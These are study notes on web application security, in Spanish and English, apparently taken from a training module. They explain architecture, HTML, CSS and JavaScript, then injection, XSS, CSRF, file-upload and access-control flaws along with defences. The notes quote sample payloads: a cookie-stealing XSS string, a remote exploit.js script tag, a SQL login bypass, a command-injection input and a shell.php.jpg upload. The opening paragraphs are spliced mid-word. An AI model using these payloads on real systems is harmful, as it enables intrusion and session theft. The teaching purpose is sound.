
Ventajas de las aplicaciones nativas
Velocidad: al usar las bibliotecas nativas del sistema operativo, cargan e interactúan más rápido.
Mayor capacidad: tienen integración mSitios web estáticos (Web 1.0)
No contienen funciones; no producen cambios en tiempo real.
Cualquier cambio de contenido requiere que un desarrollador edite la página manualmente.
Aplicaciones web (Web 2.0)

Frente a los sitios estáticos, las aplicaciones web son:

Dinámicas: el contenido cambia según la interacción del usuario.
Funcionales: ejecutan diversas funcionalidades para el usuario final.
Modulares.
Capaces de funcionar en cualquier tamaño de pantalla.
Capaces de funcionar en cualquier plataforma sin necesidad de optimización.
Aplicaciones web vs. aplicaciones nativas del SO
Ventajas de las aplicaciones web
Independientes de la plataforma: corren en el navegador de cualquier sistema operativo.
No requieren instalación ni consumen espacio en disco, porque su funcionalidad se ejecuta de forma remota en el servidor.
Unidad de versión: todos los usuarios usan la misma versión, que se actualiza en un único lugar (el servidor web), sin distribuir actualizaciones a cada usuario. Esto reduce costos de mantenimiento y soporte.ás profunda con el SO y no están limitadas a las capacidades del navegador.

Las aplicaciones web estan en constante peligro al estar disponible para cualquiera con acceso a internet por ello mismo se deben hacer buenas practicas al momento de hacer o lanzar una, tales serian pruebas de pentesting, guia de pruebas de seguridad web de OWASP asi mismo como revisar el backend y el frontend para llevar un control de esto durante el desarrollo del proyecto 

Al tener una aplicacion web y no supervisar el desarrollo y hacer buenas practicas puede tener demasiadas vulnerabilidades y esto puede afectar tanto a los clientes como al servidor ya que diferentes ataques pueden afectar el backen o el frontend, algunas de estas vulnerabilidades pueden ser las siguientes:

| Falla                                         | Escenario del mundo real                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           |
| --------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Inyección SQL                                 | Obtener nombres de usuario de Active Directory y realizar un ataque de pulverización de contraseñas contra una VPN o un portal de correo electrónico.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              |
| Inclusión de archivos                         | Leer el código fuente para encontrar una página o directorio oculto que exponga funcionalidades adicionales que puedan ser utilizadas para obtener ejecución remota de código.                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     |
| Subida de archivos sin restricciones          | Una aplicación web que permite a un usuario subir una foto de perfil que permite subir cualquier tipo de archivo (no solo imágenes). Esto se puede aprovechar para obtener el control total del servidor de la aplicación web subiendo código malicioso.                                                                                                                                                                                                                                                                                                                                                                                                                           |
| Referencia insegura a objetos directos (IDOR) | Cuando se combina con una falla como el control de acceso roto, a menudo se puede utilizar para acceder a los archivos o funcionalidades de otro usuario. Un ejemplo sería editar tu perfil de usuario navegando a una página como /user/701/edit-profile. ¡Si podemos cambiar el `701` a `702`, podríamos editar el perfil de otro usuario!                                                                                                                                                                                                                                                                                                                                       |
| Control de acceso roto                        | Otro ejemplo es una aplicación que permite a un usuario registrar una nueva cuenta. Si la funcionalidad de registro de cuentas está mal diseñada, un usuario puede realizar una escalada de privilegios al registrarse. Considera la solicitud `POST` al registrar un nuevo usuario, que envía los datos `username=bjones&password=Welcome1&email=bjones@inlanefreight.local&roleid=3`. ¿Qué pasaría si pudiéramos manipular el parámetro `roleid` y cambiarlo a `0` o `1`? Hemos visto aplicaciones del mundo real en las que este era el caso, y era posible registrar rápidamente un usuario administrador y acceder a muchas características no deseadas de la aplicación web. |

La estructura de una aplicacion web consta de varias capas que basicamente se resumen en 3 categorias que son 

- Infrestructura
- Componentes
- Arquitectura

La infrestructura aqui se pueden usar diferentes tipos de y configuraciones entre ellos estan los 

- client - server
- one server
- many servers - one database
- many servers - many databases 

Estas sirven para diferentes casos y cada empresa usa diferentes, algunas sirven para que si se ataca un servidor no afecte tanto asi mismo con la base de datos 

Los componentes de  la aplicacion web son:

1. Cliente
2. Servidor
     - Servidor web
     - Logica de aplicaciones
     - base de datos
3. Servicios
     - Integracion de terceros
     - integracion de aplicaciones web
4. Funciones

Su arquitectura tiene 3 capas que son la siguiente

|**Capa**|**Descripción**|
|---|---|
|`Capa de Presentación`|Consta de componentes de proceso de la interfaz de usuario que permiten la comunicación con la aplicación y el sistema. El cliente puede acceder a ellos a través del navegador web y se devuelven en forma de HTML, JavaScript y CSS.|
|`Capa de Aplicación`|Esta capa garantiza que todas las solicitudes del cliente (solicitudes web) se procesen correctamente. Se comprueban varios criterios, como la autorización, los privilegios y los datos que se pasan al cliente.|
|`Capa de Datos`|La capa de datos trabaja en estrecha colaboración con la capa de aplicación para determinar exactamente dónde se almacenan y se puede acceder a los datos necesarios.|
1. At its core, **CSS (Cascading Style Sheets)** is a stylesheet language used to control the visual appearance of a web page. While HTML provides the structure and content (like headings, paragraphs, and images), CSS provides the style (like colors, fonts, and layout). It separates the content from the presentation.
    
2. **Basic Syntax**  
    As covered in the module, CSS works by selecting an HTML element and applying style rules to it. The syntax is straightforward:  
    `selector { property: value; }`
    
    - **Selector**: The HTML element you want to style (e.g., `h1`, `p`, or a specific class/ID).
    - **Property**: The visual characteristic you want to change (e.g., `background-color`, `font-size`).
    - **Value**: The setting you want to apply (e.g., `black`, `10px`).
    
    For example, this code sets the background of the entire page to black and the main heading text to white and centered:
    
    ```css
    body {
      background-color: black;
    }
    
    h1 {
      color: white;
      text-align: center;
    }
    ```
    
3. **Advanced Capabilities & Frameworks**  
    CSS is not just for basic colors and fonts. It can be used for complex tasks like:
    
    - **Animations**: Creating moving objects or advanced 3D effects on a page.
    - **Dynamic Styling**: Working with JavaScript to change styles based on user actions (like mouse movement or key presses).
    
    Because writing CSS for every single element can be time-consuming, developers often use **CSS frameworks**. These are pre-written collections of CSS styles (like Bootstrap, Bulma, or SASS) that make it much faster and easier to build modern, visually appealing web applications.
    

Would you like a practice question on this, or should we move on to another topic?

### . What is JavaScript?

At its core, **JavaScript** is a programming language that brings interactivity and functionality to web pages. While HTML structures the content and CSS styles it, JavaScript is responsible for making the page dynamic and responsive to user actions.

As the module states, without JavaScript, a web page would be mostly static.

### 2. How is it Implemented?

JavaScript code is executed by a **JavaScript engine** built into every modern web browser. This is known as "client-side" execution because it happens on the user's machine, not the web server.

As covered in the section, there are two main ways to include JavaScript on a page:

- **Inline:** Placing the code directly inside `<script>` tags in the HTML file.
    
    ```html
    <script type="text/javascript">
      // JavaScript code goes here
    </script>
    ```
    
- **External:** Linking to a separate `.js` file, which is great for organization.
    
    ```html
    <script src="./script.js"></script>
    ```
    

### 3. What is it Used For?

JavaScript is used to control the behavior of a web page. Key uses include:

- **Manipulating HTML:** Dynamically changing text, images, and other elements on the page without needing to reload it. The example given shows this perfectly:
    
    ```javascript
    document.getElementById("button1").innerHTML = "Changed Text!"; 
    ```
    
- **User Interaction:** Handling events like button clicks, form submissions, and mouse movements.
- **Asynchronous Requests (Ajax):** Communicating with the web server in the background to send or retrieve data. This allows parts of a page (like a social media feed) to update in real-time.
- **Animations:** Creating complex visual effects that aren't possible with CSS alone.

### 4. What are JavaScript Frameworks?

To speed up development, programmers often use **JavaScript frameworks**. These are collections of pre-written code and libraries that simplify complex tasks. Instead of building everything from scratch, a developer can use a framework to easily implement features like user login or dynamic page updates.

The section lists some of the most common frameworks:

- **Angular**
- **React**
- **Vue**
- **jQuery**

In summary, JavaScript is the engine that powers the interactive and dynamic elements of the modern web. It runs in your browser to change what you see and react to what you do.

Otro aspecto importante que se debe cubrir a la hora de hacer una aplicacion web es revisar el codigo fuente ya que con devtools podemos ver el codigo fuente y si hubiera algo comprometedor estariamos dejandonos expuesto a algun ataque 

**Section Summary: HTML Injection**

**Key Concepts:**

- **HTML Injection:** This is a vulnerability that occurs when unfiltered user input is displayed directly on a web page. An attacker can submit malicious HTML code, which the browser will render as part of the page content.
- **Input Sanitization:** The section emphasizes that user input must be validated and sanitized on both the front-end (using JavaScript) and the back-end (on the server) to prevent this type of attack.

**Practical Application:**  
Attackers can use HTML Injection for various malicious purposes, such as defacing a webpage by altering its appearance, inserting fake login forms to steal credentials, or displaying malicious advertisements. The example shows how injecting a `<style>` tag can change the page's background.

**Watch Out For:**  
The example provided is a client-side attack. This means the changes are temporary and only affect the user who entered the input. Refreshing the page will reset it. However, if the input were stored on a server (like a user comment), the attack could become persistent and affect all visitors.

**Section Summary: Cross-Site Scripting (XSS)**

**Key Concepts:**

- **Cross-Site Scripting (XSS):** An attack that builds upon HTML Injection by injecting malicious `JavaScript` code instead of just HTML. The goal is to execute code within the victim's browser to perform more advanced attacks.
- **Types of XSS:** There are three main types. `Reflected XSS` occurs when user input is immediately displayed back. `Stored XSS` happens when malicious input is saved and shown to users later. `DOM XSS` involves user input being written directly to the HTML DOM.

**Practical Application:**  
An attacker can leverage an XSS vulnerability to steal sensitive information, such as a user's session cookie. As shown in the example payload `#"><img src=/ onerror=alert(document.cookie)>`, this allows an attacker to execute code that accesses the `document.cookie` object and displays it, which could then be used to hijack the victim's session.

**Watch Out For:**  
The root cause of XSS vulnerabilities is the same as for HTML Injection: the web application fails to properly sanitize user input before rendering it on the page.

**Cross-Site Request Forgery (CSRF)** is an attack that forces an authenticated user to submit a malicious request to a web application they are currently logged into. The attacker crafts the request, but it's the victim's browser that executes it, using the victim's session cookies and privileges.

- **Context:** Imagine you are logged into your online banking portal. An attacker tricks you into clicking a link that secretly contains a request to transfer money from your account to theirs. Because you are already authenticated, your browser sends your session cookie along with the malicious request, and the bank's server processes it as if you had made the request yourself.

### 2. How is CSRF Executed?

As the section explains, CSRF attacks often leverage other vulnerabilities like **HTML Injection** or **Cross-Site Scripting (XSS)**.

- **Example from the module:** An attacker could post a comment on a vulnerable website that contains a malicious `JavaScript` payload.
    
    ```html
    "><script src=//www.example.com/exploit.js></script>
    ```
    
- When a logged-in user (like an administrator) views this comment, their browser automatically runs the `exploit.js` file. This script could contain code to perform an action on their behalf, such as changing their account password to one known by the attacker. The server sees a valid password change request coming from an authenticated user and processes it.

### 3. Key Prevention Methods

The module highlights several ways to defend against CSRF and related injection attacks:

|Control|Description|
|---|---|
|**Sanitization**|Removing potentially harmful characters (like `<` or `>`) from user input and from data before it's displayed on a page.|
|**Validation**|Ensuring that user-submitted data is in the expected format (e.g., an email address looks like `user@example.com`).|
|**Anti-CSRF Tokens**|This is a primary defense. The server generates a unique, unpredictable token for each user session or request. This token must be included in any request that performs a state-changing action. The server validates the token before processing the request, foiling attackers who cannot guess it.|
|**SameSite Cookies**|A browser-level defense where a cookie attribute (`SameSite=Strict` or `SameSite=Lax`) tells the browser not to send cookies with cross-origin requests, which is how most CSRF attacks are initiated.|

In summary, CSRF is a dangerous vulnerability because it hijacks a user's authenticated session to perform actions without their consent. Proper defenses involve validating all state-changing requests to ensure they are intentional and originate from the application itself, not an external site.

### API Standards: SOAP vs. REST

`SOAP` and `REST` are two common standards or architectural styles for building APIs. They define the rules for how API requests and responses should be structured.

- **SOAP (Simple Object Access Protocol):**
    
    - A stricter, protocol-based standard.
    - Uses **XML** format for all messages.
    - As the module notes, it's very useful for transferring highly structured or complex data.
- **REST (Representational State Transfer):**
    
    - A more flexible and lightweight architectural style.
    - Uses the URL path to identify resources (e.g., `/users/123`).

### 1. Broken Authentication & Access Control

- **What it is:** This category covers two related flaws:
    - **Broken Authentication:** Vulnerabilities that allow an attacker to bypass login mechanisms, for example, by logging in without a password or elevating their privileges to an administrator.
    - **Broken Access Control:** Flaws that let a user access pages or perform actions they are not authorized for, like a regular user accessing an admin-only dashboard.
- **Why it matters:** These vulnerabilities directly undermine the security and trust of an application, potentially leading to complete account or system takeover.
- **Example from the section:** A simple authentication bypass can be achieved by inputting `' or 0=0 #` into a username or email field, which tricks the database into always returning a "true" result, logging the attacker in.

### 2. Malicious File Upload

- **What it is:** This vulnerability exists when a web application allows users to upload files but fails to properly validate them. An attacker can upload a malicious script (like a PHP file) instead of an expected file type (like a JPG image).
- **Why it matters:** Once the malicious script is on the server, the attacker can execute commands, potentially gaining full control over the web server.
- **Example from the section:** An attacker could bypass a weak file check by uploading a file with a double extension, like `shell.php.jpg`. The system might only check the final extension (`.jpg`) and allow the upload, but the server might execute it as a PHP script.

### 3. Command Injection

- **What it is:** This occurs when an application takes user input and uses it to build a command that is executed by the server's operating system. If the input isn't cleaned (sanitized), an attacker can inject their own commands.
- **Why it matters:** It allows an attacker to directly execute commands on the back-end server, which is a straightforward path to compromising the entire system.
- **Example from the section:** If a web application uses a user-provided IP address in a command like `ping [IP_ADDRESS]`, an attacker could provide an input like `8.8.8.8 | whoami`. The server would ping the IP and then execute the `whoami` command.

### 4. SQL Injection (SQLi)

- **What it is:** Similar to Command Injection, SQLi happens when an application uses unsanitized user input to build a database query. An attacker can inject malicious SQL code to manipulate the query's logic.
- **Why it matters:** SQLi can be used to bypass authentication, steal, modify, or delete data in the database, and in some cases, even execute commands on the database server itself.
- **Example from the section:** In a user search query like `select * from users where name like '%$searchInput%'`, an attacker could alter the search to dump database contents or bypass a login.